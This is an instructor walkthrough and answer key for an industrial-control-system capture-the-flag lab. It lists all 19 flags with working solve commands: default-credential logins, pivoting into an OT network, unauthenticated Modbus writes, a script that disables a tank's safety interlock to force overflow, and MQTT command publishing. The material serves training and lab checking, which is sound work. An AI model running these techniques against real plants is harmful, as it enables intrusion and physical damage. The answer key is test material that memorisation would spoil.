# Instructor Walkthrough / Answer Key

> **🚨 SPOILERS.** This document contains **every flag and the exact steps** to get
> it. It is for instructors and for checking the lab. Players should use
> [03-challenges.md](03-challenges.md) and the scoreboard hints instead.

The flag values below are the defaults from `.env.example`. If you ran
`scripts/gen_flags.py --randomize`, your flags differ but the **method** is
identical. Commands assume:

- `<HOST>` = the lab host (your Pi/laptop IP). Published ports: `8080` corporate,
  `8000` scoreboard, `8050` scada, `2222` jumpbox SSH.
- From the jumpbox you can use the OT **hostnames** `plc`, `hmi`, `mqtt`, `scada`
  (Docker resolves them on the OT network) or the IPs you find with `nmap`.
- The jumpbox ships `nmap`, `tcpdump` (capability‑enabled for the `engineer` user —
  no `sudo` needed), `mosquitto_sub/pub`, `curl`, and `python3` with
  `pymodbus==3.6.9`.

All 19 commands below were run end‑to‑end against the live lab → **2650/2650**.

---

## Access & Pivot

### 1. `recon` → `OTCTF{d3fault_p4ge_l34ks_recon}` (50)
Scan the host, then look at the corporate server's **response headers** (the flag is
not in the page body).

```bash
nmap -sV -p- <HOST>                       # 8080, 8000, 8050, 2222 answer
curl -I http://<HOST>:8080/               # -> X-Debug-Token: OTCTF{d3fault_p4ge_l34ks_recon}
```

### 2. `foothold` → `OTCTF{w34k_ssh_cr3ds_f00thold}` (100)
The corporate site leaks more than a header. Follow `robots.txt` to a backup dir and
read the deployment notes — they contain the engineer's SSH creds.

```bash
curl http://<HOST>:8080/robots.txt                  # Disallow: /backup/  /admin/
curl http://<HOST>:8080/backup/deploy_notes.txt     # user: engineer  password: Summer2024!  port 2222
ssh engineer@<HOST> -p 2222                          # password: Summer2024!
cat ~/flag.txt                                       # OTCTF{w34k_ssh_cr3ds_f00thold}
```

### 3. `pivot` → `OTCTF{cr0ssed_the_dmz_1nto_ot}` (150)
From the jumpbox you straddle two networks. Find the OT subnet and pull the HMI's
response header (it greets OT‑side clients with a flag).

```bash
ip -br addr                              # you have an IP on 172.30.0.0/24 too
nmap -sn 172.30.0.0/24                   # discover plc/hmi/scada/mqtt
curl -I http://hmi:5000/                 # -> X-OT-Flag: OTCTF{cr0ssed_the_dmz_1nto_ot}
```

### 4. `hmi_admin` → `OTCTF{hmi_d3fault_l0gin_pwn3d}` (100)
The HMI login uses vendor‑style defaults: `operator` / `operator`. Log in; the flag
is on the panel.

```bash
curl -s -c /tmp/j -d 'username=operator&password=operator' http://hmi:5000/login
curl -s -b /tmp/j http://hmi:5000/ | grep -o 'OTCTF{[^}]*}'
# OTCTF{hmi_d3fault_l0gin_pwn3d}
```

### 5. `plc_admin` → `OTCTF{plc_w3b_adm1n_d3faults}` (100)
The PLC's web panel uses `admin` / `admin` (OpenPLC mode: `openplc` / `openplc`).

```bash
curl -s -u admin:admin http://plc:8080/ | grep -o 'OTCTF{[^}]*}'
# OTCTF{plc_w3b_adm1n_d3faults}
```

### 6. `jb_backup` → `OTCTF{w0rld_r34dable_r00t_b4ckup}` (150)
Root's nightly backup job saved a PLC config under `/var/backups` but left it
**world‑readable** (mode `644`, still owned by `root`). The `engineer` user was
never meant to see it — classic over‑permissive backup. Enumerate what you can read.

```bash
# on the jumpbox:
ls -l /var/backups/                                  # plc01-openplc.conf.bak  (-rw-r--r-- root)
grep -i token /var/backups/plc01-openplc.conf.bak
# backup_token=OTCTF{w0rld_r34dable_r00t_b4ckup}
# hunt more broadly:
find / -maxdepth 4 -type f -perm -o=r -user root -name '*.bak' 2>/dev/null
```

---

## Modbus  (all against `plc:502`, unit id 1)

### 7. `mb_ascii` → `OTCTF{m0dbus_h0lds_n0_s3crets}` (100)
Holding registers 200.. hold ASCII, two chars per register.

```bash
python3 - <<'PY'
from pymodbus.client import ModbusTcpClient
c=ModbusTcpClient('plc',port=502); c.connect()
regs=c.read_holding_registers(200,24,slave=1).registers
print(b''.join(v.to_bytes(2,'big') for v in regs).split(b'\x00')[0].decode())
PY
# OTCTF{m0dbus_h0lds_n0_s3crets}
```

### 8. `mb_coils` → `OTCTF{b1ts_1n_the_c01l_sp4ce}` (150)
Coils 100.. carry one bit per coil; regroup MSB‑first into bytes.

```bash
python3 - <<'PY'
from pymodbus.client import ModbusTcpClient
c=ModbusTcpClient('plc',port=502); c.connect()
bits=c.read_coils(100,256,slave=1).bits
out=bytearray()
for i in range(0,len(bits),8):
    b=0
    for k in range(8):
        if bits[i+k]: b|=1<<(7-k)
    out.append(b)
print(out.split(b'\x00')[0].decode())
PY
# OTCTF{b1ts_1n_the_c01l_sp4ce}
```

### 9. `mb_sniff` → `OTCTF{sn1ffed_fc16_1n_fl1ght}` (200)
A maintenance agent writes a token to register 250 every ~12 s and clears it 0.2 s
later, so it's invisible at rest. Capture it on the wire (tcpdump needs no `sudo`
here — it's capability‑enabled for `engineer`).

```bash
tcpdump -i any -w /tmp/cap.pcap 'tcp port 502' &   # let it run ~20 s
sleep 20; kill %1
strings /tmp/cap.pcap | grep -o 'OTCTF{[^}]*}'      # falls right out
# OTCTF{sn1ffed_fc16_1n_fl1ght}
```
In Wireshark, filter `modbus` and find the **FC16 (Write Multiple Registers)** to
reference 250 — the payload bytes are ASCII.

### 10. `mb_write` → `OTCTF{unauth_wr1te_1s_1mpact}` (200)
A "diagnostic unlock": write the magic `0x1337` to register 300, then read the reveal
at 301. No authentication required — that's the point.

```bash
python3 - <<'PY'
from pymodbus.client import ModbusTcpClient
import time
c=ModbusTcpClient('plc',port=502); c.connect()
c.write_register(300,0x1337,slave=1)      # unauthenticated write
time.sleep(2)
regs=c.read_holding_registers(301,24,slave=1).registers
print(b''.join(v.to_bytes(2,'big') for v in regs).split(b'\x00')[0].decode())
PY
# OTCTF{unauth_wr1te_1s_1mpact}
```

### 11. `mb_safety` → `OTCTF{s4fety_1nterl0ck_bypass}` (250)
Defeat the high‑level interlock (coil 11) **and** drive the raw tank to overflow.
Enter maintenance mode (coil 10), force the raw pump (coil 12) and inlet valve
(coil 14) on, and keep the interlock off until `PLANT_STATE` (reg 40) latches `3`
(UNSAFE). The flag appears at register 330.

```bash
python3 - <<'PY'
from pymodbus.client import ModbusTcpClient
import time
c=ModbusTcpClient('plc',port=502); c.connect()
st=None
for _ in range(90):
    c.write_coil(11,False,slave=1)   # INTERLOCK off
    c.write_coil(10,True ,slave=1)   # MAINT_MODE on
    c.write_coil(12,True ,slave=1)   # MAN_PUMP_RAW on
    c.write_coil(14,True ,slave=1)   # MAN_VALVE_INLET open
    st=c.read_holding_registers(40,1,slave=1).registers[0]
    if st==3: break
    time.sleep(1)
regs=c.read_holding_registers(330,24,slave=1).registers
print("PLANT_STATE=",st, b''.join(v.to_bytes(2,'big') for v in regs).split(b'\x00')[0].decode())
PY
# PLANT_STATE= 3  OTCTF{s4fety_1nterl0ck_bypass}
```
Watch it happen live on SCADA (`:8050`) — the raw tank climbs past 100 % and the
banner turns UNSAFE. (Restart the PLC to clear the latch: `make` target or
`docker compose restart plc_soft plantsim`.)

### 12. `mb_endian` → `OTCTF{sw4p_th3_byt3s_3ndian}` (150)
Registers 400.. hold ASCII again, but each 16‑bit word is stored **byte‑swapped**
(little‑endian bytes). Decode it the naive big‑endian way and you get scrambled
pairs; swap the two bytes of every register first and it reads cleanly. This is the
single most common real‑world Modbus gotcha — vendors disagree on word/byte order.

```bash
python3 - <<'PY'
from pymodbus.client import ModbusTcpClient
c=ModbusTcpClient('plc',port=502); c.connect()
regs=c.read_holding_registers(400,24,slave=1).registers
naive   = b''.join(v.to_bytes(2,'big')    for v in regs)   # wrong order
swapped = b''.join(v.to_bytes(2,'little') for v in regs)   # byte-swap each word
print("naive  :", naive.split(b'\x00')[0].decode('latin1'))
print("swapped:", swapped.split(b'\x00')[0].decode())
PY
# naive  : TOTC{Fwsp4t_3hb_tys33_dnai}n
# swapped: OTCTF{sw4p_th3_byt3s_3ndian}
```

---

## MQTT  (broker `mqtt:1883`, anonymous)

### 13. `mqtt_wild` → `OTCTF{mqtt_w1ldcard_l1stener}` (100)
Subscribe to everything; retained messages arrive immediately.

```bash
mosquitto_sub -h mqtt -t '#' -v -W 3
# ... blauwater/plant/maintenance/notice  ... Remote diagnostic token: OTCTF{mqtt_w1ldcard_l1stener}
```

### 14. `mqtt_creds` → `OTCTF{r3tained_s3crets_0n_bus}` (150)
A "nightly backup" job retains a JSON config blob on a corporate topic — it leaks a
reused credential *and* a flag.

```bash
mosquitto_sub -h mqtt -t '#' -v -W 3 | grep backup/config
# blauwater/corp/it/backup/config {... "engineer_vpn":{"user":"engineer","password":"Summer2024!"},
#                                      "flag":"OTCTF{r3tained_s3crets_0n_bus}"}
```

### 15. `mqtt_cmd` → `OTCTF{publ1sh_1s_als0_c0ntr0l}` (200)
The broker isn't only for *reading*. A retained **readme** advertises a diagnostic
command channel: publish a request and the plant bridge replies on a response topic.
On an unauthenticated broker, publish access is control access.

```bash
# 1) discover the channel (retained hint):
mosquitto_sub -h mqtt -t '#' -v -W 3 | grep diag/readme
# blauwater/plant/diag/readme  -> publish "DIAG" or "SELFTEST" to blauwater/plant/diag/request

# 2) listen on the response topic, then publish the request:
mosquitto_sub -h mqtt -t 'blauwater/plant/diag/response' -v -W 4 &
sleep 1; mosquitto_pub -h mqtt -t 'blauwater/plant/diag/request' -m 'DIAG'
# blauwater/plant/diag/response OTCTF{publ1sh_1s_als0_c0ntr0l}
```

---

## Forensics & Creative

### 16. `pcap` → `OTCTF{pcap_h1des_pl41n_s1ght}` (200)
An old "incident" capture on the jumpbox (`/opt/engineering`) hides exfiltrated data
in plain sight inside an MQTT PUBLISH payload.

```bash
# on the jumpbox:
strings /opt/engineering/capture.pcap | grep -o 'OTCTF{[^}]*}'
# or copy it off and open in Wireshark:  scp -P 2222 engineer@<HOST>:/opt/engineering/capture.pcap .
# tshark -r capture.pcap -Y mqtt
# OTCTF{pcap_h1des_pl41n_s1ght}
```

### 17. `stego` → `OTCTF{b4se64_1n_plc_b4ckup}` (150)
A Structured‑Text backup of the PLC logic (`/opt/engineering`) has a base64 "note to
self" in a comment.

```bash
grep -A1 'base64' /opt/engineering/plant_backup.st        # find the long base64 string
echo 'T1RDVEZ7YjRzZTY0XzFuX3BsY19iNGNrdXB9' | base64 -d    # decode it
# OTCTF{b4se64_1n_plc_b4ckup}
```

### 18. `web_source` → `OTCTF{v13w_s0urce_st1ll_w0rks}` (50)
Back on the corporate site, the flag isn't in a header this time — it's a leftover
developer comment in the **HTML source**. View‑source still works.

```bash
curl -s http://<HOST>:8080/ | grep -o 'OTCTF{[^}]*}'
# <!-- staging build OTCTF{v13w_s0urce_st1ll_w0rks} | TODO(dev): strip debug comments ... -->
```

### 19. `historian` → `OTCTF{csv_h1des_a_s3cret_r0w}` (100)
The engineer exported a trend/historian CSV to `/opt/engineering`. Almost every row
is ordinary telemetry — but one `operator_note` cell (and a trailing comment line)
carry a flag. Don't eyeball thousands of rows; grep it.

```bash
# on the jumpbox:
grep -o 'OTCTF{[^}]*}' /opt/engineering/trend_export.csv
# OTCTF{csv_h1des_a_s3cret_r0w}
#   (appears in the operator_note column; also in the trailing "# exported by ..." comment)
```

---

## Submitting & scoring

Submit each flag on the scoreboard UI (`http://<HOST>:8000`) or via the API:

```bash
curl -s -X POST http://<HOST>:8000/submit \
  -H 'Content-Type: application/json' \
  -d '{"flag":"OTCTF{d3fault_p4ge_l34ks_recon}"}'
# {"ok":true,"id":"recon","points":50,"score":50,...}
```

All 19 → **2650 / 2650 pts, 19/19 flags**. Wrong flags return
`{"ok":false,"msg":"Not a valid flag."}`.

## Full flag table

| Flag id | Value | Pts |
|---------|-------|----:|
| recon | `OTCTF{d3fault_p4ge_l34ks_recon}` | 50 |
| foothold | `OTCTF{w34k_ssh_cr3ds_f00thold}` | 100 |
| pivot | `OTCTF{cr0ssed_the_dmz_1nto_ot}` | 150 |
| hmi_admin | `OTCTF{hmi_d3fault_l0gin_pwn3d}` | 100 |
| plc_admin | `OTCTF{plc_w3b_adm1n_d3faults}` | 100 |
| jb_backup | `OTCTF{w0rld_r34dable_r00t_b4ckup}` | 150 |
| mb_ascii | `OTCTF{m0dbus_h0lds_n0_s3crets}` | 100 |
| mb_coils | `OTCTF{b1ts_1n_the_c01l_sp4ce}` | 150 |
| mb_sniff | `OTCTF{sn1ffed_fc16_1n_fl1ght}` | 200 |
| mb_write | `OTCTF{unauth_wr1te_1s_1mpact}` | 200 |
| mb_safety | `OTCTF{s4fety_1nterl0ck_bypass}` | 250 |
| mb_endian | `OTCTF{sw4p_th3_byt3s_3ndian}` | 150 |
| mqtt_wild | `OTCTF{mqtt_w1ldcard_l1stener}` | 100 |
| mqtt_creds | `OTCTF{r3tained_s3crets_0n_bus}` | 150 |
| mqtt_cmd | `OTCTF{publ1sh_1s_als0_c0ntr0l}` | 200 |
| pcap | `OTCTF{pcap_h1des_pl41n_s1ght}` | 200 |
| stego | `OTCTF{b4se64_1n_plc_b4ckup}` | 150 |
| web_source | `OTCTF{v13w_s0urce_st1ll_w0rks}` | 50 |
| historian | `OTCTF{csv_h1des_a_s3cret_r0w}` | 100 |
| | **Total** | **2650** |
